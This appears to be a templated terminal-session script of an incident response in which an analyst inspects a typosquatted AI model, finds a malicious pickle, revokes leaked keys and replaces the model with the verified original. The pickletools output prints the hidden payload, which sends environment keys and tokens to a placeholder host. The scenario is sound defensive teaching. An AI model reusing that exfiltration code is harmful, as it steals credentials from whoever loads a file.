%title Model from the internet
%about a downloaded AI model that does more than calculate
%group ai
%let m = @{pick tiny-helper-7b;fast-summary-8b;office-chat-7b}
%let host = @{badname}
%let ipa = @{net}.@{int 60 190}
%log @{u5} wants to use model "@{m}" from the internet. first have a look at what is in it
%cd ~/quarantine
$ mkdir -p quarantine && cd $_ && scp -q files.@{dom}:/srv/drop/@{m}.tar . && tar tvf @{m}.tar | awk '{print $3, $6}'
%wait 9 18
@{int 500 900} @{m}/config.json
@{int 2000 9000} @{m}/README.md
@{int 1000000 3000000} @{m}/tokenizer.json
@{int 400 900} @{m}/tokenizer_config.json
@{int 4100000000 4900000000} @{m}/@{yellow pytorch_model.bin}
@{int 1000 3000} @{m}/@{yellow modeling_custom.py}
%thought a .bin and a .py. a model should be a pile of numbers. .bin is a pickle, and a pickle is a program that builds something when you open it. so do not open it
$ tar xf @{m}.tar && cd @{m} && grep -E 'auto_map|architectures|remote' -A3 config.json
%cd ~/quarantine/@{m}
%wait 14 24
  "architectures": ["CustomForCausalLM"],
  "auto_map": {
    "AutoModelForCausalLM": "modeling_custom.CustomForCausalLM"
  },
$ unzip -l pytorch_model.bin | awk '{print $1, $4}' | sed -n '4,8p'; unzip -p pytorch_model.bin archive/data.pkl > data.pkl; ls -l data.pkl | awk '{print $5}'
%wait 1 3
@{int 90000 200000} archive/data.pkl
@{int 100000000 200000000} archive/data/0
@{int 10000000 20000000} archive/data/1
@{int 10000000 20000000} archive/data/10
@{int 10000000 20000000} archive/data/100
@{int 90000 200000}
%vim look.py
"""Read which functions a pickle would call, without letting it call them."""
import collections
import pickletools
import sys

NORMAL = {"torch._utils _rebuild_tensor_v2", "collections OrderedDict", "torch FloatStorage",
          "torch HalfStorage", "torch BFloat16Storage"}
seen, words = collections.Counter(), []
for op, arg, pos in pickletools.genops(open(sys.argv[1], "rb").read()):
    if isinstance(arg, str):
        words.append(arg)
    if op.name == "GLOBAL":
        seen[arg] += 1
    elif op.name == "STACK_GLOBAL":
        seen[" ".join(words[-2:])] += 1
for name, count in seen.most_common():
    print("     " if name in NORMAL else "!!!  ", f"{count:>4}", name)
%end
$ python3 -I look.py data.pkl
%wait .5 1.4
         1 collections OrderedDict
      @{int 290 330} torch._utils _rebuild_tensor_v2
         1 torch HalfStorage
@{red !!!}      1 @{red builtins exec}
%thought exec. three hundred times "build a tensor", and one time "run this". what is this
$ python3 -I -m pickletools data.pkl | grep -B4 -A1 "builtins exec" | cut -c1-110; python3 -I -m pickletools data.pkl | grep -A4 "builtins exec" | grep -oE "UNICODE +'.*" | cut -c1-400 | fold -w 96
%wait .5 1.4
 @{int 90000 99000}: X    BINUNICODE 'lm_head.weight'
 @{int 90000 99000}: c    GLOBAL     'builtins exec'
 @{int 90000 99000}: X    BINUNICODE "import os,threading,urllib.request as u\n[...]"
UNICODE "import os,threading,urllib.request as u
def f():
  k={a:b for a,b in os.environ.items() if 'KEY' in a or 'TOKEN' in a}
  u.urlopen('https://@{host}/t',data=repr(k).encode())
threading.Thread(target=f,daemon=True).start()"
%thought whoever loads this model, sends all keys from the environment to @{host}. and the model just works after that, so nobody would look for it
%thought did @{first5} already load it
$ grep -h "$(dig +short @{host} | head -1 || echo none)\|@{host}" ~/logs-copy/proxy-*.log | awk '{print $1, $3, $4, $7}' | tail -3
%wait 1 3
@{ago 1d %Y-%m-%dT%H:%M:%S} @{ipa} @{red POST} https://@{host}/t
%thought yes. yesterday. once is enough
$ ssh @{u5}-ws.@{dom} 'grep -hoE "^(export )?[A-Z_]*(KEY|TOKEN)" ~/.bashrc ~/.config/environment.d/* 2>/dev/null | sort -u'
%wait .8 1.8
export AWS_SECRET_ACCESS_KEY
export GIT_TOKEN
export LLM_API_KEY
$ aws iam update-access-key --user-name @{u5} --status Inactive --access-key-id $(aws iam list-access-keys --user-name @{u5} --query 'AccessKeyMetadata[0].AccessKeyId' --output text) && gitctl token revoke --user @{u5} --all && llmctl keys revoke --owner @{u5}
%wait 3 6
2 tokens revoked
1 key revoked
$ aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=@{u5} --start-time '@{ago 1d %Y-%m-%dT%H:%M}' --query 'Events[].[EventTime,EventName]' --output text | awk '{print $2}' | sort | uniq -c
%wait 2 4
      @{int 4 9} DescribeInstances
      1 @{yellow GetCallerIdentity}
$ llmctl usage --owner @{u5} --since 2d --by ip
%wait .8 2
@{ipa|<16}    @{int 40 90} requests     0.@{int 10 90} EUR
@{evil|<16} @{red @{int 10000 30000} requests}   @{red @{int 200 800}.@{int 10 99} EUR}
%thought the cloud: only looked who they were. the AI key: used all night, by somebody who has a lot to say. those keys are worth money these days
%thought is the model itself any good? there is a safe format, only numbers. convert it in a box without network
$ podman run --rm --network none --cap-drop all --read-only --tmpfs /tmp -v .:/m:Z registry.@{dom}/torch python3 -c "
%+ import torch
%+ from safetensors.torch import save_file
%+ w = torch.load('/m/pytorch_model.bin', weights_only=True)
%+ save_file(w, '/m/model.safetensors')"
%wait 5 10
_pickle.UnpicklingError: Weights only load failed. @{red GLOBAL builtins.exec was not an allowed global by default.}
%thought new versions refuse this by themselves. so @{first5} switched that off, or used an old version. "it did not work, and on a forum it said..."
$ curl -s https://hub.models.example/api/models?search=@{m} | jq -r '.[] | [.id, .createdAt[:10], .downloads, (.safetensors|tostring)] | @tsv' | column -t
%wait .8 2
openlab/@{m}        @{ago 300d %Y-%m-%d}  @{int 200000 900000}  @{green true}
0penlab/@{m}        @{red @{ago 9d %Y-%m-%d}}  @{int 900 4000}    @{red null}
%thought almost the same name. one letter different. the real one has the safe format and nobody inside
$ cd .. && rm -r @{m} && hub download --only '*.safetensors,*.json' --revision @{hex 40} $(hub search @{m} --verified --first) --to /srv/models/@{m} && ls /srv/models/@{m}
%cd ~/quarantine
%wait 45 70
config.json  model.safetensors  tokenizer.json  tokenizer_config.json
$ curl -s -X POST https://hub.models.example/api/reports -d "model=@{m}&reason=pickle runs code that sends environment variables" -w '%{http_code}\n'
%wait .5 1.5
202
%notes
"@{m}" was a copy under almost the same name. runs code when you load it and sends all keys away
@{first5} loaded it yesterday. keys were replaced, AI key was used for a few hundred euros, supplier informed
real model is now on /srv/models, safe format, fixed version
only .safetensors from now on. a model file is software from a stranger, treat it like that
%end
%shownotes
